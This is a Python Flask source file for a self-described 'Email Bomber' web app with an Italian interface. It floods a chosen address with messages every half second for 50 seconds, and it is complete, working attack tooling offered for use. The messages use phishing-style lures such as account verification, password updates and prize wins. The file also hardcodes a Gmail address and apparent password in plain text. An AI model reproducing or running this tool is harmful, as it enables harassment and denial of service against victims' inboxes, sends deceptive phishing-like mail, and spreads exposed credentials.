from flask import Flask, jsonify, request
import os
import random
import base64
import json
import urllib.request

app = Flask(__name__)

MY_EMAIL = 'jjbbbvc567@gmail.com'
MY_PASSWORD = 'zpkevvprppdzouyn'

def send_email(to_email, subject, body):
    try:
        url = 'https://www.googleapis.com/upload/gmail/v1/users/me/messages/send?uploadType=media'
        
        raw = create_raw(to_email, subject, body)
        
        req = urllib.request.Request(url)
        req.add_header('Content-Type', 'message/rfc822')
        req.add_header('Authorization', 'Basic ' + base64.b64encode((MY_EMAIL + ':' + MY_PASSWORD).encode()).decode())
        
        response = urllib.request.urlopen(req, data=raw.encode(), timeout=15)
        result = response.read().decode()
        return {"ok": True, "data": result}
    except Exception as e:
        return {"ok": False, "error": str(e)}

def create_raw(to_email, subject, body):
    msg = f"From: {MY_EMAIL}\r\nTo: {to_email}\r\nSubject: {subject}\r\nContent-Type: text/plain; charset=utf-8\r\n\r\n{body}"
    return base64.urlsafe_b64encode(msg.encode()).decode()

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{width:100%;max-width:400px;text-align:center}
h1{font-size:2rem;margin-bottom:5px}
.sub{color:#888;margin-bottom:25px;font-size:0.9rem}
.box{background:#1a1a3e;border-radius:16px;padding:20px;border:1px solid #2a2a5a}
label{display:block;text-align:left;margin-bottom:5px;color:#aaa;font-size:0.85rem}
input{width:100%;padding:14px;background:#0f0f23;border:2px solid #333;border-radius:12px;color:#fff;font-size:1rem;outline:none;margin-bottom:15px}
input:focus{border-color:#e74c3c}
.btns{display:flex;gap:10px;margin-bottom:15px}
.btn{flex:1;padding:14px;border:none;border-radius:12px;font-size:1rem;font-weight:bold;cursor:pointer}
.btn-test{background:#333;color:#fff}
.btn-bomb{background:#e74c3c;color:#fff}
.result{padding:12px;border-radius:10px;font-size:0.9rem;display:none;margin-bottom:10px;word-break:break-all}
.ok{background:#1a3a1a;color:#4caf50;display:block}
.err{background:#3a1a1a;color:#e74c3c;display:block}
.counter{font-size:2.5rem;font-weight:bold;color:#e74c3c;margin:15px 0}
.bar{width:100%;height:8px;background:#222;border-radius:4px;overflow:hidden;margin-bottom:10px;display:none}
.fill{height:100%;background:#e74c3c;width:0%;transition:width 0.3s}
</style>
</head>
<body>
<div class="container">
<h1>💣 EMAIL BOMBER</h1>
<p class="sub">Manda tante email finché si blocca</p>
<div class="box">
<label>📧 Email destinatario</label>
<input type="email" id="email" placeholder="esempio@gmail.com">
<div class="btns">
<button class="btn btn-test" onclick="test()">📧 TEST</button>
<button class="btn btn-bomb" onclick="bomb()">💣 BOMBARDA</button>
</div>
<div class="result" id="res"></div>
<div class="counter" id="cnt" style="display:none">0</div>
<div class="bar" id="bar"><div class="fill" id="fill"></div></div>
<p id="st" style="color:#888;font-size:0.8rem;display:none">Invio...</p>
</div>
</div>
<script>
function show(t,m){var r=document.getElementById('res');r.textContent=t;r.className='result '+m}

function test(){
show('⏳ Test...','');
fetch('/send?email='+encodeURIComponent(document.getElementById('email').value))
.then(r=>r.json())
.then(d=>{if(d.ok){show('✅ Email inviata!','ok')}else{show('❌ '+d.error,'err')}})
.catch(e=>{show('❌ '+e,'err')})
}

function bomb(){
var e=document.getElementById('email').value;
if(!e){show('❌ Metti un email!','err');return}
document.getElementById('cnt').style.display='block';
document.getElementById('bar').style.display='block';
document.getElementById('st').style.display='block';
var c=0;
var iv=setInterval(function(){
fetch('/send?email='+encodeURIComponent(e))
.then(r=>r.json())
.then(d=>{c++;document.getElementById('cnt').textContent=c;document.getElementById('fill').style.width=(c/100*100)+'%'})
},500);
setTimeout(()=>{clearInterval(iv);show('✅ Completato! '+c+' email inviate!','ok');document.getElementById('st').style.display='none'},50000);
}
</script>
</body>
</html>'''

@app.route('/send')
def send():
    to_email = request.args.get('email', '')
    if not to_email:
        return jsonify({"ok": False, "error": "Metti un'email"})
    
    subjects = [
        "Offerta esclusiva!",
        "Fattura n." + str(random.randint(1000,9999)),
        "Ordine confermato #" + str(random.randint(100,999)),
        "Account in scadenza",
        "Newsletter settimanale",
        "Promo limitata!",
        "Verifica account",
        "Hai vinto!",
        "Notifica importante",
        "Aggiornamento sicurezza"
    ]
    
    bodies = [
        "Clicca qui per saperne di piu!",
        "In allegato la fattura.",
        "Il tuo ordine e stato confermato.",
        "Verifica il tuo account entro 24h.",
        "Leggi le novita della settimana.",
        "Offerta valida solo oggi!",
        "Conferma la tua identita.",
        "Complimenti! Hai vinto un premio!",
        "Controlla la tua casella.",
        "Aggiorna la password ora."
    ]
    
    i = random.randint(0, len(subjects)-1)
    result = send_email(to_email, subjects[i], bodies[i])
    return jsonify(result)

@app.route('/test')
def test():
    result = send_email(MY_EMAIL, "Test Email Bomber", "Se leggi questo, funziona!")
    return jsonify(result)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)